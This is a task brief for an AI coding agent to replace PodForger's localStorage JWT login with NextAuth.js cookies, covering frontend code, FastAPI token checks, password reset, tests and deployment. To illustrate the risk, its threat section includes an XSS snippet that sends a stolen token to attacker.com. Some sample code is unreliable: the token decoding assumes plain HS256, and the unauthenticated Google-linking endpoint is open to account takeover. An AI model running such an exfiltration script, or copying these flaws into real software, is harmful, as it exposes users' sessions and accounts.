# NextAuth.js Migration - AI Agent Prompt

**Agent Type**: Backend Architect + Frontend Developer (combined)
**Estimated Time**: 3-4 days (20-25 hours)
**Priority**: CRITICAL (Blocking production launch)

---

## Task Overview

You are tasked with **completely replacing the current custom JWT authentication system with NextAuth.js** in the PodForger application. The current implementation stores JWT tokens in localStorage, which is vulnerable to XSS attacks. Your goal is to implement a secure, production-ready authentication system using NextAuth.js with httpOnly cookies.

---

## Current State Analysis

### Existing Authentication Implementation

**Frontend** (Next.js 16 + React 19):
- Location: `frontend/lib/auth/`
- Current approach: Custom JWT tokens stored in `localStorage`
- Authentication flows: Email/password login, registration
- Auth context: `frontend/lib/contexts/AuthContext.tsx`
- Protected routes: HOC wrapper checking localStorage for JWT

**Backend** (FastAPI + Python):
- Location: `backend/app/api/v1/auth.py`
- Current approach: JWT generation using `python-jose` library
- Endpoints:
  - `POST /api/v1/auth/register` - User registration
  - `POST /api/v1/auth/login` - Email/password login
  - `POST /api/v1/auth/logout` - Token invalidation (client-side only)
  - `GET /api/v1/auth/me` - Get current user
- User model: `backend/app/models/user.py` (uses bcrypt for password hashing)
- Dependencies: `backend/app/api/dependencies.py` (`get_current_user` function)

**Database**:
- Users table: `users` (18 fields including email, hashed_password, first_name, last_name, tier_id, is_verified, etc.)
- Schema: See `docs/db_datamodel.md`

---

## Security Vulnerability (CRITICAL)

**Problem**: JWT tokens stored in `localStorage` are accessible to any JavaScript code, including XSS attacks.

**Attack Vector**:
```javascript
// Attacker injects malicious script via XSS vulnerability
<script>
  const token = localStorage.getItem('jwt_token');
  fetch('https://attacker.com/steal', {
    method: 'POST',
    body: JSON.stringify({ token })
  });
</script>
```

**Impact**:
- Attacker can impersonate any user
- Access user's podcasts, billing info, personal data
- Make purchases or modify content
- **This MUST be fixed before production launch**

---

## Requirements

### Functional Requirements

1. **Authentication Methods**:
   - ✅ Email/password login (credentials provider)
   - ✅ Google OAuth (future: GitHub, Twitter)
   - ✅ Password reset via email (time-limited tokens)
   - ⚠️ 2FA/TOTP (optional for V1, design with extensibility in mind)

2. **Session Management**:
   - ✅ httpOnly cookies (JavaScript cannot access)
   - ✅ SameSite=lax attribute (CSRF protection)
   - ✅ Secure=true (HTTPS only)
   - ✅ 30-day session expiration
   - ✅ Automatic token refresh

3. **User Experience**:
   - ✅ Seamless login/logout (no page refresh)
   - ✅ Session persistence across browser tabs
   - ✅ Automatic redirect to login for protected pages
   - ✅ Redirect back to original page after login
   - ✅ Loading states during authentication

4. **API Integration**:
   - ✅ Backend validates NextAuth.js JWT tokens
   - ✅ All protected API endpoints check session
   - ✅ Consistent user object shape across frontend/backend
   - ✅ Graceful handling of expired sessions (401 → redirect to login)

5. **Migration Path**:
   - ✅ Zero downtime migration (existing users not logged out)
   - ✅ Backward compatibility during transition (optional: support both JWT + NextAuth for 24 hours)
   - ✅ Database schema unchanged (use existing `users` table)

---

### Non-Functional Requirements

1. **Security**:
   - ✅ No JWT tokens in localStorage or sessionStorage
   - ✅ httpOnly cookies immune to XSS theft
   - ✅ CSRF protection via SameSite attribute
   - ✅ Secure password reset flow (time-limited, single-use tokens)
   - ✅ Rate limiting on login endpoint (5 attempts/minute per IP)

2. **Performance**:
   - ✅ Session validation <50ms (in-memory JWT verification, no DB lookup)
   - ✅ Login flow <2 seconds end-to-end
   - ✅ OAuth redirect <3 seconds

3. **Compatibility**:
   - ✅ Works with Next.js 16 App Router
   - ✅ Works with React 19
   - ✅ Works with FastAPI backend
   - ✅ Works with existing PostgreSQL schema

4. **Testability**:
   - ✅ Unit tests for authentication hooks
   - ✅ Integration tests for login/logout flows
   - ✅ E2E tests for OAuth (Playwright)
   - ✅ 80%+ code coverage for auth code

---

## Detailed Implementation Plan

### Phase 1: Frontend - NextAuth.js Setup (6-8 hours)

#### Step 1.1: Install Dependencies
```bash
cd frontend
npm install next-auth
npm install -D @types/next-auth
```

#### Step 1.2: Create NextAuth.js Route Handler
**File**: `frontend/app/api/auth/[...nextauth]/route.ts`

**Requirements**:
- Configure NextAuth.js with Credentials and Google providers
- JWT strategy with custom callbacks
- Custom session callback to include user tier, is_verified
- Error handling and logging
- Secure cookie configuration

**Expected Output**:
```typescript
import NextAuth, { type NextAuthOptions } from 'next-auth';
import CredentialsProvider from 'next-auth/providers/credentials';
import GoogleProvider from 'next-auth/providers/google';

export const authOptions: NextAuthOptions = {
  providers: [
    CredentialsProvider({
      name: 'Credentials',
      credentials: {
        email: { label: "Email", type: "email" },
        password: { label: "Password", type: "password" }
      },
      async authorize(credentials) {
        // TODO: Call backend /api/v1/auth/login
        // Return user object or null
      }
    }),
    GoogleProvider({
      clientId: process.env.GOOGLE_CLIENT_ID!,
      clientSecret: process.env.GOOGLE_CLIENT_SECRET!,
      authorization: {
        params: {
          prompt: "consent",
          access_type: "offline",
          response_type: "code"
        }
      }
    })
  ],
  session: {
    strategy: 'jwt',
    maxAge: 30 * 24 * 60 * 60,  // 30 days
  },
  cookies: {
    sessionToken: {
      name: 'podforger-session',
      options: {
        httpOnly: true,
        sameSite: 'lax',
        path: '/',
        secure: process.env.NODE_ENV === 'production',
      }
    }
  },
  pages: {
    signIn: '/auth/signin',
    signOut: '/auth/signout',
    error: '/auth/error',
    verifyRequest: '/auth/verify-request',
  },
  callbacks: {
    async jwt({ token, user, account }) {
      // TODO: Add custom fields to JWT
    },
    async session({ session, token }) {
      // TODO: Add custom fields to session
    },
    async signIn({ user, account, profile }) {
      // TODO: Handle Google OAuth user creation/linking
    }
  },
  events: {
    async signIn({ user, account, profile, isNewUser }) {
      // TODO: Log successful login to audit_logs
    },
    async signOut({ token }) {
      // TODO: Log signout to audit_logs
    }
  }
};

const handler = NextAuth(authOptions);
export { handler as GET, handler as POST };
```

**Validation**:
- [ ] NextAuth.js route accessible at `/api/auth/signin`
- [ ] Session token cookie named `podforger-session`
- [ ] Cookie attributes: httpOnly=true, sameSite=lax, secure=true (prod)

---

#### Step 1.3: Update Authentication Hooks
**File**: `frontend/lib/hooks/useAuth.ts`

**Requirements**:
- Replace localStorage JWT logic with NextAuth.js hooks
- Expose user, isAuthenticated, isLoading, signIn, signOut
- Handle loading states properly
- Type-safe user object

**Expected Output**:
```typescript
import { useSession, signIn as nextAuthSignIn, signOut as nextAuthSignOut } from 'next-auth/react';
import type { User } from '@/lib/types/user';

export function useAuth() {
  const { data: session, status } = useSession();

  const signIn = async (email: string, password: string) => {
    const result = await nextAuthSignIn('credentials', {
      email,
      password,
      redirect: false,
    });

    if (result?.error) {
      throw new Error(result.error);
    }

    return result;
  };

  const signOut = async () => {
    await nextAuthSignOut({ redirect: false });
  };

  return {
    user: session?.user as User | undefined,
    isAuthenticated: !!session,
    isLoading: status === 'loading',
    signIn,
    signOut,
  };
}
```

**Validation**:
- [ ] `useAuth()` returns correct user object
- [ ] `isAuthenticated` true when logged in, false otherwise
- [ ] `isLoading` true during session fetch
- [ ] No localStorage access anywhere in this file

---

#### Step 1.4: Update API Client
**File**: `frontend/lib/api/client.ts`

**Requirements**:
- Remove JWT token from headers
- Add `credentials: 'include'` to send cookies automatically
- Handle 401 Unauthorized (expired session → redirect to login)
- No manual token management

**Expected Output**:
```typescript
import { getSession } from 'next-auth/react';

export async function apiCall<T>(
  endpoint: string,
  options: RequestInit = {}
): Promise<T> {
  const session = await getSession();

  if (!session) {
    throw new Error('Not authenticated');
  }

  const response = await fetch(`${process.env.NEXT_PUBLIC_API_URL}${endpoint}`, {
    ...options,
    headers: {
      'Content-Type': 'application/json',
      ...options.headers,
      // Session cookie automatically sent by browser
    },
    credentials: 'include',  // Send cookies with request
  });

  if (response.status === 401) {
    // Session expired, redirect to login
    window.location.href = '/auth/signin';
    throw new Error('Session expired');
  }

  if (!response.ok) {
    const error = await response.json();
    throw new Error(error.detail || 'API request failed');
  }

  return response.json();
}
```

**Validation**:
- [ ] `credentials: 'include'` present on all API calls
- [ ] 401 responses redirect to login page
- [ ] No JWT token in request headers
- [ ] Session cookie automatically sent by browser

---

#### Step 1.5: Update All Components
**Files**: All components using `localStorage.getItem('jwt_token')`

**Search Pattern**:
```bash
cd frontend
grep -r "localStorage.getItem" --include="*.tsx" --include="*.ts"
grep -r "localStorage.setItem" --include="*.tsx" --include="*.ts"
grep -r "jwt_token" --include="*.tsx" --include="*.ts"
```

**Requirements**:
- Replace all `localStorage` JWT access with `useAuth()` hook
- Update protected route HOCs to use NextAuth.js
- Update login/logout button handlers
- Remove JWT token from all API call headers

**Example Refactor**:
```typescript
// ❌ BEFORE: localStorage JWT
const token = localStorage.getItem('jwt_token');
if (!token) {
  router.push('/auth/signin');
}

// ✅ AFTER: NextAuth.js
const { isAuthenticated, isLoading } = useAuth();

if (isLoading) {
  return <LoadingSpinner />;
}

if (!isAuthenticated) {
  router.push('/auth/signin');
}
```

**Validation**:
- [ ] `grep -r "localStorage" frontend/` returns ZERO matches for JWT
- [ ] All protected pages use NextAuth.js session check
- [ ] All API hooks use `useAuth()` instead of localStorage

---

#### Step 1.6: Create SessionProvider Wrapper
**File**: `frontend/app/providers.tsx`

**Requirements**:
- Wrap entire app with NextAuth.js `SessionProvider`
- Enable session persistence across browser tabs
- Handle session refetch on window focus

**Expected Output**:
```typescript
'use client';

import { SessionProvider } from 'next-auth/react';
import { ReactNode } from 'react';

export function Providers({ children }: { children: ReactNode }) {
  return (
    <SessionProvider
      refetchInterval={5 * 60}  // Refetch session every 5 minutes
      refetchOnWindowFocus={true}
    >
      {children}
    </SessionProvider>
  );
}
```

**Update Root Layout**:
```typescript
// frontend/app/layout.tsx
import { Providers } from './providers';

export default function RootLayout({ children }) {
  return (
    <html lang="en">
      <body>
        <Providers>
          {children}
        </Providers>
      </body>
    </html>
  );
}
```

**Validation**:
- [ ] SessionProvider wraps entire application
- [ ] Session persists across browser tabs
- [ ] Session refetches on window focus

---

### Phase 2: Backend - Session Validation (6-8 hours)

#### Step 2.1: Install Dependencies
```bash
cd backend
pip install python-jose[cryptography] python-multipart
```

#### Step 2.2: Update Environment Variables
**File**: `backend/.env`

**Add**:
```bash
# NextAuth.js configuration
NEXTAUTH_SECRET=<generate-random-32-char-string>
NEXTAUTH_URL=https://www.podforger.com

# Google OAuth (for NextAuth.js)
GOOGLE_CLIENT_ID=<from-google-cloud-console>
GOOGLE_CLIENT_SECRET=<from-google-cloud-console>

# Frontend URL (for CORS)
FRONTEND_URL=https://www.podforger.com
```

**Generate Secret**:
```bash
openssl rand -base64 32
```

---

#### Step 2.3: Create NextAuth.js Token Validator
**File**: `backend/app/core/nextauth.py`

**Requirements**:
- Validate NextAuth.js JWT from cookie
- Extract user ID and custom fields (tier, is_verified)
- Handle token expiration gracefully
- Log authentication failures for security monitoring

**Expected Output**:
```python
import jwt
from fastapi import HTTPException, Cookie
from typing import Optional
from app.core.config import settings

def decode_nextauth_token(token: str) -> dict:
    """
    Decode and validate NextAuth.js JWT token.

    Args:
        token: JWT token string from podforger-session cookie

    Returns:
        dict: Decoded token payload with user info

    Raises:
        HTTPException: If token is invalid or expired
    """
    try:
        # NextAuth.js uses HS256 algorithm with NEXTAUTH_SECRET
        payload = jwt.decode(
            token,
            settings.NEXTAUTH_SECRET,
            algorithms=["HS256"],
            options={
                "verify_signature": True,
                "verify_exp": True,
                "verify_iat": True,
            }
        )

        return payload

    except jwt.ExpiredSignatureError:
        raise HTTPException(
            status_code=401,
            detail="Session expired. Please log in again."
        )
    except jwt.InvalidTokenError as e:
        raise HTTPException(
            status_code=401,
            detail=f"Invalid session token: {str(e)}"
        )

async def validate_session_cookie(
    podforger_session: Optional[str] = Cookie(None)
) -> dict:
    """
    Extract and validate session cookie.

    Args:
        podforger_session: Session cookie from request

    Returns:
        dict: Validated token payload

    Raises:
        HTTPException: If cookie missing or invalid
    """
    if not podforger_session:
        raise HTTPException(
            status_code=401,
            detail="Not authenticated. No session cookie found."
        )

    return decode_nextauth_token(podforger_session)
```

**Validation**:
- [ ] Function decodes NextAuth.js JWT correctly
- [ ] Expired tokens raise 401 error
- [ ] Invalid tokens raise 401 error
- [ ] Missing cookies raise 401 error

---

#### Step 2.4: Update Authentication Dependency
**File**: `backend/app/api/dependencies.py`

**Requirements**:
- Replace JWT token extraction from Authorization header with cookie
- Fetch user from database using ID from NextAuth.js token
- Cache user object (optional optimization)
- Handle edge cases (user deleted, user banned)

**Expected Output**:
```python
from fastapi import Depends, HTTPException, Cookie
from sqlalchemy.ext.asyncio import AsyncSession
from typing import Optional

from app.core.database import get_db
from app.core.nextauth import validate_session_cookie
from app.models.user import User
from app.crud.user import get_user_by_id

async def get_current_user(
    session_payload: dict = Depends(validate_session_cookie),
    db: AsyncSession = Depends(get_db)
) -> User:
    """
    Get current authenticated user from NextAuth.js session.

    Args:
        session_payload: Validated NextAuth.js token payload
        db: Database session

    Returns:
        User: Current authenticated user

    Raises:
        HTTPException: If user not found or inactive
    """
    # Extract user ID from NextAuth.js token
    # NextAuth.js stores user ID in 'sub' field
    user_id = session_payload.get("sub")

    if not user_id:
        raise HTTPException(
            status_code=401,
            detail="Invalid session: user ID not found"
        )

    # Fetch user from database
    user = await get_user_by_id(db, user_id)

    if not user:
        raise HTTPException(
            status_code=401,
            detail="User not found. Session may be stale."
        )

    if not user.is_active:
        raise HTTPException(
            status_code=403,
            detail="User account is inactive"
        )

    return user

async def get_current_verified_user(
    current_user: User = Depends(get_current_user)
) -> User:
    """
    Require user to have verified email.
    """
    if not current_user.is_verified:
        raise HTTPException(
            status_code=403,
            detail="Email verification required"
        )

    return current_user
```

**Validation**:
- [ ] `get_current_user` dependency works with all protected endpoints
- [ ] User ID extracted from NextAuth.js token
- [ ] Database lookup returns correct user
- [ ] Inactive users rejected with 403

---

#### Step 2.5: Update CORS Configuration
**File**: `backend/app/main.py`

**Requirements**:
- Allow cookies from frontend domain
- Set `allow_credentials=True`
- Specify exact origins (no wildcards)

**Expected Output**:
```python
from fastapi.middleware.cors import CORSMiddleware

app.add_middleware(
    CORSMiddleware,
    allow_origins=[
        "https://www.podforger.com",      # Production frontend
        "https://podforger.com",           # Root domain redirect
        "http://localhost:3000",           # Development frontend
    ],
    allow_credentials=True,  # ✅ REQUIRED for cookies
    allow_methods=["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS"],
    allow_headers=["Content-Type", "Authorization"],
    expose_headers=["X-RateLimit-Remaining", "X-RateLimit-Reset"],
)
```

**Validation**:
- [ ] `allow_credentials=True` set
- [ ] `allow_origins` contains frontend domain
- [ ] No wildcard origins (`*`)

---

#### Step 2.6: Add Google OAuth Endpoint
**File**: `backend/app/api/v1/auth.py`

**Requirements**:
- Handle Google OAuth callback from NextAuth.js
- Create user if doesn't exist (email from Google profile)
- Link existing user if email matches
- Return user object for NextAuth.js session

**Expected Output**:
```python
from fastapi import APIRouter, Depends, HTTPException
from sqlalchemy.ext.asyncio import AsyncSession
from pydantic import BaseModel, EmailStr

from app.core.database import get_db
from app.crud.user import get_user_by_email, create_user
from app.models.user import User

router = APIRouter()

class GoogleAuthPayload(BaseModel):
    email: EmailStr
    name: str
    picture: Optional[str] = None
    sub: str  # Google user ID

@router.post("/oauth/google")
async def google_oauth_callback(
    payload: GoogleAuthPayload,
    db: AsyncSession = Depends(get_db)
):
    """
    Handle Google OAuth callback from NextAuth.js.

    Creates new user if email doesn't exist, or links to existing user.
    """
    # Check if user exists
    user = await get_user_by_email(db, payload.email)

    if not user:
        # Create new user from Google profile
        name_parts = payload.name.split(' ', 1)
        first_name = name_parts[0]
        last_name = name_parts[1] if len(name_parts) > 1 else ''

        user = await create_user(
            db,
            email=payload.email,
            first_name=first_name,
            last_name=last_name,
            password=None,  # OAuth users don't have password
            google_id=payload.sub,
            is_verified=True,  # Google emails are pre-verified
            avatar_url=payload.picture
        )
    else:
        # Link Google account to existing user
        if not user.google_id:
            user.google_id = payload.sub
            user.is_verified = True  # Mark as verified
            await db.commit()

    # Return user object for NextAuth.js session
    return {
        "id": str(user.id),
        "email": user.email,
        "name": f"{user.first_name} {user.last_name}",
        "tier": user.tier.name if user.tier else "free",
        "is_verified": user.is_verified,
    }
```

**Database Migration** (if needed):
```python
# Add google_id column to users table
# backend/alembic/versions/YYYY_MM_DD_add_google_id.py

def upgrade():
    op.add_column('users', sa.Column('google_id', sa.String(255), nullable=True))
    op.create_index('ix_users_google_id', 'users', ['google_id'], unique=True)

def downgrade():
    op.drop_index('ix_users_google_id', 'users')
    op.drop_column('users', 'google_id')
```

**Validation**:
- [ ] Google OAuth creates new user with email
- [ ] Existing users linked to Google account
- [ ] Google emails marked as verified
- [ ] `google_id` stored in database

---

### Phase 3: Password Reset (3-4 hours)

#### Step 3.1: Create Password Reset Token Table
**Database Migration**: `backend/alembic/versions/YYYY_MM_DD_add_password_reset_tokens.py`

```python
def upgrade():
    op.create_table(
        'password_reset_tokens',
        sa.Column('id', sa.UUID(), nullable=False),
        sa.Column('user_id', sa.UUID(), nullable=False),
        sa.Column('token', sa.String(255), nullable=False, unique=True),
        sa.Column('expires_at', sa.DateTime(), nullable=False),
        sa.Column('used_at', sa.DateTime(), nullable=True),
        sa.Column('created_at', sa.DateTime(), nullable=False, server_default=sa.text('NOW()')),
        sa.ForeignKeyConstraint(['user_id'], ['users.id'], ondelete='CASCADE'),
        sa.PrimaryKeyConstraint('id')
    )
    op.create_index('ix_password_reset_tokens_token', 'password_reset_tokens', ['token'], unique=True)
    op.create_index('ix_password_reset_tokens_user_id', 'password_reset_tokens', ['user_id'])
```

**Why Separate Table**:
- Time-limited tokens (expire in 1 hour)
- Single-use tokens (prevent reuse)
- Audit trail (when token was used)

---

#### Step 3.2: Implement Password Reset Flow
**File**: `backend/app/api/v1/auth.py`

**Requirements**:
- Generate secure random token (32 bytes, URL-safe)
- Store token with 1-hour expiration
- Send email with reset link
- Validate token before allowing password change
- Mark token as used after successful reset

**Expected Output**:
```python
import secrets
from datetime import datetime, timedelta
from app.services.email_service import send_email

@router.post("/forgot-password")
async def forgot_password(
    email: EmailStr,
    db: AsyncSession = Depends(get_db)
):
    """
    Initiate password reset flow.

    Always returns success message to prevent email enumeration.
    """
    user = await get_user_by_email(db, email)

    # Always return success (don't reveal if email exists)
    success_message = {
        "message": "If that email exists, a password reset link was sent."
    }

    if not user:
        return success_message

    # Generate secure random token
    token = secrets.token_urlsafe(32)
    expires_at = datetime.utcnow() + timedelta(hours=1)

    # Store token in database
    reset_token = PasswordResetToken(
        user_id=user.id,
        token=token,
        expires_at=expires_at
    )
    db.add(reset_token)
    await db.commit()

    # Send email with reset link
    reset_link = f"{settings.FRONTEND_URL}/auth/reset-password?token={token}"

    await send_email(
        to=user.email,
        subject="Password Reset Request",
        body=f"""
        Hello {user.first_name},

        You requested a password reset for your PodForger account.

        Click here to reset your password:
        {reset_link}

        This link expires in 1 hour.

        If you didn't request this, please ignore this email.

        - The PodForger Team
        """
    )

    return success_message


@router.post("/reset-password")
async def reset_password(
    token: str,
    new_password: str,
    db: AsyncSession = Depends(get_db)
):
    """
    Reset password using token from email.
    """
    # Find token in database
    reset_token = await db.execute(
        select(PasswordResetToken)
        .where(PasswordResetToken.token == token)
        .where(PasswordResetToken.used_at.is_(None))
    )
    reset_token = reset_token.scalar_one_or_none()

    if not reset_token:
        raise HTTPException(
            status_code=400,
            detail="Invalid or expired reset token"
        )

    # Check expiration
    if reset_token.expires_at < datetime.utcnow():
        raise HTTPException(
            status_code=400,
            detail="Reset token has expired"
        )

    # Update user password
    user = await get_user_by_id(db, reset_token.user_id)
    hashed_password = pwd_context.hash(new_password)
    user.hashed_password = hashed_password

    # Mark token as used
    reset_token.used_at = datetime.utcnow()

    await db.commit()

    # Send confirmation email
    await send_email(
        to=user.email,
        subject="Password Changed Successfully",
        body=f"""
        Hello {user.first_name},

        Your password was successfully changed.

        If you didn't make this change, please contact support immediately.

        - The PodForger Team
        """
    )

    return {"message": "Password reset successful"}
```

**Validation**:
- [ ] Token expires after 1 hour
- [ ] Token single-use (cannot reuse)
- [ ] Email doesn't reveal if address exists
- [ ] Confirmation email sent after reset

---

### Phase 4: Testing (4-6 hours)

#### Step 4.1: Unit Tests

**Frontend Tests**: `frontend/tests/unit/hooks/useAuth.test.ts`
```typescript
import { renderHook } from '@testing-library/react';
import { useAuth } from '@/lib/hooks/useAuth';

describe('useAuth', () => {
  it('returns user when session exists', () => {
    // Mock NextAuth.js session
    // Assert user object returned
  });

  it('returns null when no session', () => {
    // Mock no session
    // Assert isAuthenticated = false
  });

  it('signIn calls NextAuth.js with credentials', async () => {
    // Mock signIn
    // Assert called with email/password
  });
});
```

**Backend Tests**: `backend/tests/unit/core/test_nextauth.py`
```python
import pytest
from app.core.nextauth import decode_nextauth_token, validate_session_cookie

def test_decode_valid_token():
    """Test decoding valid NextAuth.js token."""
    token = generate_test_token(user_id="123", expires_in=3600)
    payload = decode_nextauth_token(token)
    assert payload["sub"] == "123"

def test_decode_expired_token():
    """Test decoding expired token raises exception."""
    token = generate_test_token(user_id="123", expires_in=-3600)
    with pytest.raises(HTTPException) as exc:
        decode_nextauth_token(token)
    assert exc.value.status_code == 401
```

---

#### Step 4.2: Integration Tests

**Frontend E2E**: `frontend/tests/e2e/auth.spec.ts` (Playwright)
```typescript
import { test, expect } from '@playwright/test';

test('login with email/password', async ({ page }) => {
  await page.goto('/auth/signin');

  await page.fill('input[name="email"]', 'test@example.com');
  await page.fill('input[name="password"]', 'password123');
  await page.click('button[type="submit"]');

  // Should redirect to dashboard
  await expect(page).toHaveURL('/dashboard');

  // Should see user's name
  await expect(page.locator('nav')).toContainText('Test User');
});

test('session persists across page refresh', async ({ page }) => {
  // Login
  await page.goto('/auth/signin');
  await page.fill('input[name="email"]', 'test@example.com');
  await page.fill('input[name="password"]', 'password123');
  await page.click('button[type="submit"]');
  await expect(page).toHaveURL('/dashboard');

  // Refresh page
  await page.reload();

  // Should still be logged in
  await expect(page).toHaveURL('/dashboard');
  await expect(page.locator('nav')).toContainText('Test User');
});

test('logout clears session', async ({ page }) => {
  // Login first
  await page.goto('/auth/signin');
  await page.fill('input[name="email"]', 'test@example.com');
  await page.fill('input[name="password"]', 'password123');
  await page.click('button[type="submit"]');

  // Logout
  await page.click('button:has-text("Logout")');

  // Should redirect to login
  await expect(page).toHaveURL('/auth/signin');

  // Should not have session cookie
  const cookies = await page.context().cookies();
  const sessionCookie = cookies.find(c => c.name === 'podforger-session');
  expect(sessionCookie).toBeUndefined();
});

test('protected page redirects to login when not authenticated', async ({ page }) => {
  await page.goto('/dashboard/podcasts');

  // Should redirect to login
  await expect(page).toHaveURL(/\/auth\/signin/);
});

test('API calls include session cookie', async ({ page }) => {
  // Login
  await page.goto('/auth/signin');
  await page.fill('input[name="email"]', 'test@example.com');
  await page.fill('input[name="password"]', 'password123');
  await page.click('button[type="submit"]');

  // Monitor network requests
  const requests: any[] = [];
  page.on('request', request => {
    if (request.url().includes('/api/v1/')) {
      requests.push(request);
    }
  });

  // Navigate to podcasts page (triggers API call)
  await page.goto('/dashboard/podcasts');
  await page.waitForLoadState('networkidle');

  // Verify API call includes credentials
  expect(requests.length).toBeGreaterThan(0);
  const apiRequest = requests[0];

  // Check cookies sent with request
  const cookies = await page.context().cookies();
  const sessionCookie = cookies.find(c => c.name === 'podforger-session');
  expect(sessionCookie).toBeDefined();
});
```

**Backend Integration**: `backend/tests/integration/api/test_auth.py`
```python
import pytest
from httpx import AsyncClient

@pytest.mark.asyncio
async def test_protected_endpoint_requires_session(client: AsyncClient):
    """Test protected endpoint rejects request without session cookie."""
    response = await client.get("/api/v1/podcasts")
    assert response.status_code == 401
    assert "Not authenticated" in response.json()["detail"]

@pytest.mark.asyncio
async def test_protected_endpoint_with_valid_session(
    client: AsyncClient,
    test_user
):
    """Test protected endpoint accepts request with valid session cookie."""
    # Generate NextAuth.js token for test user
    token = generate_nextauth_token(user_id=str(test_user.id))

    # Set session cookie
    client.cookies.set("podforger-session", token)

    # Call protected endpoint
    response = await client.get("/api/v1/podcasts")
    assert response.status_code == 200

@pytest.mark.asyncio
async def test_expired_session_returns_401(client: AsyncClient, test_user):
    """Test expired session token returns 401."""
    # Generate expired token
    token = generate_nextauth_token(
        user_id=str(test_user.id),
        expires_in=-3600  # Expired 1 hour ago
    )

    client.cookies.set("podforger-session", token)

    response = await client.get("/api/v1/podcasts")
    assert response.status_code == 401
    assert "expired" in response.json()["detail"].lower()
```

---

#### Step 4.3: Manual Testing Checklist

**Authentication Flows**:
- [ ] Register new user with email/password
- [ ] Login with email/password
- [ ] Login with Google OAuth
- [ ] Logout clears session
- [ ] Session persists across browser tabs
- [ ] Session persists after browser restart (30-day expiration)
- [ ] Expired session redirects to login

**Password Reset**:
- [ ] Request password reset email
- [ ] Click reset link in email
- [ ] Set new password
- [ ] Login with new password
- [ ] Old password doesn't work
- [ ] Expired token (>1 hour) rejected
- [ ] Used token rejected (single-use)

**Security**:
- [ ] Session cookie has httpOnly=true
- [ ] Session cookie has sameSite=lax
- [ ] Session cookie has secure=true (production)
- [ ] No JWT in localStorage
- [ ] DevTools → Application → Local Storage → Empty
- [ ] DevTools → Application → Cookies → `podforger-session` visible

**Error Handling**:
- [ ] Invalid credentials show error message
- [ ] Network errors handled gracefully
- [ ] Rate limiting works (5 failed logins = lockout)
- [ ] 401 responses redirect to login

---

### Phase 5: Migration & Deployment (2-3 hours)

#### Step 5.1: Environment Variables

**Production `.env` Files**:

**Frontend** (Vercel):
```bash
NEXTAUTH_URL=https://www.podforger.com
NEXTAUTH_SECRET=<generate-with-openssl-rand-base64-32>
NEXT_PUBLIC_API_URL=https://api.podforger.com
GOOGLE_CLIENT_ID=<from-google-cloud-console>
GOOGLE_CLIENT_SECRET=<from-google-cloud-console>
```

**Backend** (Hetzner VPS):
```bash
NEXTAUTH_SECRET=<same-as-frontend>
FRONTEND_URL=https://www.podforger.com
GOOGLE_CLIENT_ID=<same-as-frontend>
GOOGLE_CLIENT_SECRET=<same-as-frontend>
```

---

#### Step 5.2: Google OAuth Setup

1. **Create Google Cloud Project**:
   - Go to https://console.cloud.google.com
   - Create new project: "PodForger"
   - Enable Google+ API

2. **Create OAuth Credentials**:
   - APIs & Services → Credentials → Create Credentials → OAuth 2.0 Client ID
   - Application type: Web application
   - Name: PodForger Production
   - Authorized JavaScript origins: `https://www.podforger.com`
   - Authorized redirect URIs: `https://www.podforger.com/api/auth/callback/google`
   - Copy Client ID and Client Secret

3. **Configure OAuth Consent Screen**:
   - User type: External
   - App name: PodForger
   - User support email: support@podforger.com
   - Scopes: email, profile
   - Test users: Add your email for testing

---

#### Step 5.3: Migration Strategy (Zero Downtime)

**Option A: Hard Cutover** (Recommended for V1):
1. Deploy frontend with NextAuth.js
2. Deploy backend with NextAuth.js validation
3. All users logged out (one-time inconvenience)
4. Users re-login with new system

**Option B: Gradual Migration** (Complex, only if needed):
1. Deploy backend supporting BOTH JWT header + NextAuth.js cookie
2. Deploy frontend with NextAuth.js
3. Existing users continue with JWT (localStorage)
4. New logins use NextAuth.js (cookies)
5. After 30 days (max session lifetime), all users migrated
6. Remove JWT header support

**Recommendation**: Option A (hard cutover) is simpler and acceptable for pre-launch.

---

#### Step 5.4: Deployment Steps

1. **Database Migration**:
   ```bash
   ssh deploy@api.podforger.com
   cd /home/deploy/podforger/backend
   alembic upgrade head  # Adds password_reset_tokens, google_id
   ```

2. **Backend Deployment**:
   ```bash
   # Update .env with NEXTAUTH_SECRET, GOOGLE_CLIENT_*
   docker compose pull backend
   docker compose up -d backend
   docker compose logs -f backend  # Verify no errors
   ```

3. **Frontend Deployment**:
   ```bash
   # Vercel dashboard → Environment Variables → Add all NEXTAUTH_* vars
   # Push to main branch (triggers automatic deployment)
   git push origin main
   ```

4. **Verification**:
   ```bash
   # Test login flow
   curl https://api.podforger.com/health

   # Check frontend loads
   curl https://www.podforger.com

   # Test authentication
   # 1. Visit https://www.podforger.com/auth/signin
   # 2. Login with test account
   # 3. Verify redirected to dashboard
   # 4. Check DevTools → Cookies → podforger-session exists
   ```

---

## Success Criteria

### Functional Requirements
- [ ] Users can login with email/password
- [ ] Users can login with Google OAuth
- [ ] Users can reset password via email
- [ ] Session persists for 30 days
- [ ] Session persists across browser tabs
- [ ] Logout clears session immediately
- [ ] Protected pages redirect to login when not authenticated
- [ ] API calls automatically include session cookie

### Security Requirements
- [ ] No JWT tokens in localStorage
- [ ] Session cookie has httpOnly=true
- [ ] Session cookie has sameSite=lax
- [ ] Session cookie has secure=true (production)
- [ ] Password reset tokens expire after 1 hour
- [ ] Password reset tokens single-use only
- [ ] Rate limiting on login endpoint (5/minute)
- [ ] CORS configured with explicit origins

### Testing Requirements
- [ ] All unit tests passing (80%+ coverage)
- [ ] All integration tests passing
- [ ] All E2E tests passing (Playwright)
- [ ] Manual testing checklist complete
- [ ] No regressions in existing functionality

### Performance Requirements
- [ ] Login flow completes in <2 seconds
- [ ] Session validation <50ms (no DB lookup)
- [ ] Page load with auth check <500ms

### Code Quality
- [ ] No `localStorage` references for JWT in codebase
- [ ] TypeScript strict mode passing
- [ ] No console.log statements
- [ ] No TODO comments (create GitHub issues instead)
- [ ] All files formatted (Prettier)

---

## Deliverables

### Code Changes
1. **Frontend**:
   - `app/api/auth/[...nextauth]/route.ts` (NextAuth.js config)
   - `lib/hooks/useAuth.ts` (updated hook)
   - `lib/api/client.ts` (updated API client)
   - `app/providers.tsx` (SessionProvider wrapper)
   - All components using `localStorage` updated
   - Tests: `tests/unit/hooks/useAuth.test.ts`, `tests/e2e/auth.spec.ts`

2. **Backend**:
   - `core/nextauth.py` (token validation)
   - `api/dependencies.py` (updated get_current_user)
   - `api/v1/auth.py` (password reset, Google OAuth)
   - `models/password_reset_token.py` (new model)
   - Migration: `alembic/versions/YYYY_MM_DD_add_password_reset_tokens.py`
